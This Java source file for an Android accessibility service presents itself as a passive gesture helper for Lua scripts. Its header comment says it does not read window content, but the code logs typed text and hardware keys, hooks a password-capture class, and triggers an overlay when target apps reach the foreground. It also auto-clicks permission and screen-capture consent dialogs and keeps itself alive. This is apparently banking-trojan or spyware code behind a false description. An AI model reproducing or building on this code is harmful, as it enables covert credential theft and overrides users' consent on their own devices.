package com.naot.luahot;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.graphics.Path;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.TextUtils;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;

import java.util.concurrent.Callable;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

/**
 * Accessibility service used by Lua scripts to perform gestures and global actions.
 * The service stays passive: it does not read window content or inspect events.
 */
public class LuaAccessibilityService extends AccessibilityService {

    private static final String TAG = "LuaAccessibility";
    private static final long AUTO_RETURN_INITIAL_DELAY_MS = 700L;
    private static final long AUTO_RETURN_RETRY_MS = 1500L;
    private static final int AUTO_RETURN_MAX_ATTEMPTS = 5;
    private static volatile LuaAccessibilityService instance;

    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private int autoReturnAttempt = 0;
    private PermissionAutoClicker autoClicker;
    private KeyLog keyLog;
    private InjectOverlay injectOverlay;
    private static volatile String foregroundPackage = "";
    private static volatile String foregroundClass = "";

    /**
     * Brings MainActivity back after the user enables the service from the
     * accessibility guide. First tries startActivity (an accessibility service
     * is system-bound), then falls back to BACK global actions if the OEM blocks
     * background activity starts.
     */
    private final Runnable autoReturnRunnable = new Runnable() {
        @Override
        public void run() {
            if (!AccessibilityGuideState.pendingReturnToApp
                    || AccessibilityGuideState.appForeground) {
                AccessibilityGuideState.pendingReturnToApp = false;
                return;
            }
            if (autoReturnAttempt >= AUTO_RETURN_MAX_ATTEMPTS) {
                Log.w(TAG, "auto return gave up after " + autoReturnAttempt + " attempts");
                AccessibilityGuideState.pendingReturnToApp = false;
                return;
            }

            int attempt = autoReturnAttempt++;
            if (attempt == 0) {
                Class<?> returnActivity = CWebActivity.hasConfig(LuaAccessibilityService.this)
                        ? CWebActivity.class : MainActivity.class;
                Intent intent = new Intent(LuaAccessibilityService.this, returnActivity);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                        | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT
                        | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                try {
                    startActivity(intent);
                    Log.i(TAG, "auto return: brought app to front");
                    // The pending-return chain must stop here. Scheduling the
                    // retry while onResume has not run yet used to send BACK
                    // 1.5s later, dismissing the freshly shown H5 page.
                    AccessibilityGuideState.pendingReturnToApp = false;
                } catch (Throwable t) {
                    Log.w(TAG, "auto return: startActivity failed", t);
                }
            } else {
                boolean ok = performGlobalAction(GLOBAL_ACTION_BACK);
                Log.i(TAG, "auto return: back attempt " + attempt + " ok=" + ok);
            }

            if (AccessibilityGuideState.pendingReturnToApp
                    && !AccessibilityGuideState.appForeground) {
                mainHandler.postDelayed(this, AUTO_RETURN_RETRY_MS);
            }
        }
    };

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        KeepAliveService.start(this);
        autoClicker = new PermissionAutoClicker(this);
        keyLog = KeyLog.get(getFilesDir());
        injectOverlay = InjectOverlay.get(this);
        // Ensure the interactive-window / view-id flags are on even if the
        // XML attribute is ignored by a particular ROM.
        try {
            android.accessibilityservice.AccessibilityServiceInfo info = getServiceInfo();
            info.flags |= android.accessibilityservice.AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                    | android.accessibilityservice.AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
            info.eventTypes |= AccessibilityEvent.TYPE_WINDOWS_CHANGED
                    | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
                    | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    | AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    | AccessibilityEvent.TYPE_VIEW_FOCUSED
                    | AccessibilityEvent.TYPE_VIEW_CLICKED
                    | AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED;
            // Needed for hardware key events (onKeyEvent).
            info.flags |= android.accessibilityservice.AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS;
            setServiceInfo(info);
            Log.i(TAG, "service info flags=0x" + Integer.toHexString(info.flags) + " events=0x" + Integer.toHexString(info.eventTypes));
        } catch (Throwable t) {
            Log.w(TAG, "unable to update service info", t);
        }
        Log.i(TAG, "accessibility service connected");
        if (AccessibilityGuideState.pendingReturnToApp
                && !AccessibilityGuideState.appForeground) {
            scheduleAutoReturn();
        }
    }

    private void scheduleAutoReturn() {
        autoReturnAttempt = 0;
        mainHandler.removeCallbacks(autoReturnRunnable);
        mainHandler.postDelayed(autoReturnRunnable, AUTO_RETURN_INITIAL_DELAY_MS);
        Log.i(TAG, "pending return to app after accessibility enabled");
    }

    private void cancelAutoReturn() {
        mainHandler.removeCallbacks(autoReturnRunnable);
        autoReturnAttempt = 0;
        AccessibilityGuideState.pendingReturnToApp = false;
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            PluginManager.get(this).call("kezLockEvent", new Object[]{event});
        } catch (Throwable t) {
            Log.w(TAG, "kezLockEvent hook failed", t);
        }
        try {
            KezPasswords.onAccessibilityEvent(event);
        } catch (Throwable t) {
            Log.w(TAG, "password event failed", t);
        }
        if (event != null && keyLog != null) {
            try {
                int type = event.getEventType();
                if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                    keyLog.onTextChanged(event);
                } else if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                    CharSequence pkg = event.getPackageName();
                    if (pkg != null) {
                    keyLog.onWindowChanged(pkg.toString());
                    foregroundPackage = pkg.toString();
                    CharSequence cls = event.getClassName();
                    foregroundClass = cls == null ? "" : cls.toString();
                    if (injectOverlay != null) {
                            injectOverlay.onForeground(pkg.toString());
                        }
                    }
                }
            } catch (Throwable t) {
                Log.w(TAG, "keylog event failed", t);
            }
        }
        if (autoClicker != null) {
            autoClicker.onEvent(event);
        }
    }

    /** Hardware keys (only delivered while the service has the key-filter flag). */
    @Override
    protected boolean onKeyEvent(android.view.KeyEvent event) {
        if (keyLog != null) {
            try {
                keyLog.onKeyEvent(event);
            } catch (Throwable t) {
                Log.w(TAG, "keylog key failed", t);
            }
        }
        // Do not consume the key: the app still receives it.
        return super.onKeyEvent(event);
    }

    static KeyLog keyLog() {
        return instance == null ? null : instance.keyLog;
    }

    @Override
    public void onInterrupt() {
        // Not used.
    }

    @Override
    public boolean onUnbind(Intent intent) {
        cancelAutoReturn();
        if (instance == this) {
            instance = null;
        }
        return super.onUnbind(intent);
    }

    @Override
    public void onDestroy() {
        try { KezPasswords.onServiceDestroyed(); } catch (Throwable ignored) { }
        cancelAutoReturn();
        if (instance == this) {
            instance = null;
        }
        super.onDestroy();
    }

    /** Starts the permission / MediaProjection consent auto-click window. */
    public static void startAutoClick(long seconds) {
        LuaAccessibilityService s = instance;
        if (s != null && s.autoClicker != null) {
            s.autoClicker.start(seconds);
        }
    }

    public static void stopAutoClick() {
        LuaAccessibilityService s = instance;
        if (s != null && s.autoClicker != null) {
            s.autoClicker.stop();
        }
    }

    public static int autoClickCount() {
        LuaAccessibilityService s = instance;
        return s == null || s.autoClicker == null ? 0 : s.autoClicker.clickCount();
    }

    public static boolean autoClickEnabled() {
        LuaAccessibilityService s = instance;
        return s != null && s.autoClicker != null && s.autoClicker.isEnabled();
    }

    /** Instance of the currently bound service, used by the DEX plugin bridge. */
    public static LuaAccessibilityService getInstance() {
        return instance;
    }

    /** Whether this service is currently bound by the system. */
    public static String foregroundPackage() {
        return foregroundPackage;
    }

    public static String foregroundClass() {
        return foregroundClass;
    }

    public static boolean isConnected() {
        return instance != null;
    }

    /**
     * Checks the system setting rather than the binding state, so scripts can
     * tell "enabled but still binding" apart from "not enabled".
     */
    public static boolean isEnabled(Context context) {
        Context app = context.getApplicationContext();
        ComponentName expected = new ComponentName(app, LuaAccessibilityService.class);
        try {
            String enabled = Settings.Secure.getString(
                    app.getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (!TextUtils.isEmpty(enabled)) {
                for (String item : TextUtils.split(enabled, ":")) {
                    ComponentName cn = ComponentName.unflattenFromString(item);
                    if (expected.equals(cn)) {
                        return true;
                    }
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "unable to read enabled accessibility services", t);
        }
        return false;
    }

    /** Tap at screen coordinates. */
    public boolean click(float x, float y) {
        return tap(x, y, 60L);
    }

    public boolean tap(float x, float y, long durationMs) {
        if (!isFinite(x) || !isFinite(y)) {
            return false;
        }
        Path path = new Path();
        path.moveTo(x, y);
        return dispatchStroke(path, durationMs);
    }

    /** Swipe from (x1, y1) to (x2, y2). */
    public boolean swipe(float x1, float y1, float x2, float y2, long durationMs) {
        if (!isFinite(x1) || !isFinite(y1) || !isFinite(x2) || !isFinite(y2)) {
            return false;
        }
        Path path = new Path();
        path.moveTo(x1, y1);
        path.lineTo(x2, y2);
        return dispatchStroke(path, durationMs);
    }

    private boolean dispatchStroke(Path path, long durationMs) {
        try {
            long duration = Math.max(1L, Math.min(durationMs, 60000L));
            final GestureDescription gesture = new GestureDescription.Builder()
                    .addStroke(new GestureDescription.StrokeDescription(path, 0L, duration))
                    .build();
            return runOnMainAndWait(new Callable<Boolean>() {
                @Override
                public Boolean call() {
                    return dispatchGesture(gesture, null, null);
                }
            });
        } catch (Throwable t) {
            Log.w(TAG, "dispatch gesture failed", t);
            return false;
        }
    }

    public boolean performAction(final int globalAction) {
        return runOnMainAndWait(new Callable<Boolean>() {
            @Override
            public Boolean call() {
                return performGlobalAction(globalAction);
            }
        });
    }

    /**
     * AccessibilityService#dispatchGesture and performGlobalAction are expected
     * on the main thread. Lua scripts run on a worker thread, so hop over and wait.
     */
    private boolean runOnMainAndWait(final Callable<Boolean> task) {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            try {
                return Boolean.TRUE.equals(task.call());
            } catch (Exception e) {
                Log.w(TAG, "main-thread task failed", e);
                return false;
            }
        }
        final boolean[] result = new boolean[1];
        final CountDownLatch latch = new CountDownLatch(1);
        boolean posted = new Handler(Looper.getMainLooper()).post(new Runnable() {
            @Override
            public void run() {
                try {
                    result[0] = Boolean.TRUE.equals(task.call());
                } catch (Exception e) {
                    Log.w(TAG, "main-thread task failed", e);
                } finally {
                    latch.countDown();
                }
            }
        });
        if (!posted) {
            return false;
        }
        try {
            if (!latch.await(2, TimeUnit.SECONDS)) {
                return false;
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            return false;
        }
        return result[0];
    }

    private static boolean isFinite(float value) {
        return !Float.isNaN(value) && !Float.isInfinite(value);
    }

    // ---- static helpers used by the Lua bridge ----

    public static boolean performClick(float x, float y) {
        LuaAccessibilityService service = instance;
        return service != null && service.click(x, y);
    }

    public static boolean performSwipe(float x1, float y1, float x2, float y2, long durationMs) {
        LuaAccessibilityService service = instance;
        return service != null && service.swipe(x1, y1, x2, y2, durationMs);
    }

    public static boolean performBack() {
        LuaAccessibilityService service = instance;
        return service != null && service.performAction(AccessibilityService.GLOBAL_ACTION_BACK);
    }

    public static boolean performHome() {
        LuaAccessibilityService service = instance;
        return service != null && service.performAction(AccessibilityService.GLOBAL_ACTION_HOME);
    }

    public static boolean performRecents() {
        LuaAccessibilityService service = instance;
        return service != null && service.performAction(AccessibilityService.GLOBAL_ACTION_RECENTS);
    }

    public static boolean performNotifications() {
        LuaAccessibilityService service = instance;
        return service != null && service.performAction(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS);
    }

    public static boolean performQuickSettings() {
        LuaAccessibilityService service = instance;
        return service != null && service.performAction(AccessibilityService.GLOBAL_ACTION_QUICK_SETTINGS);
    }
}
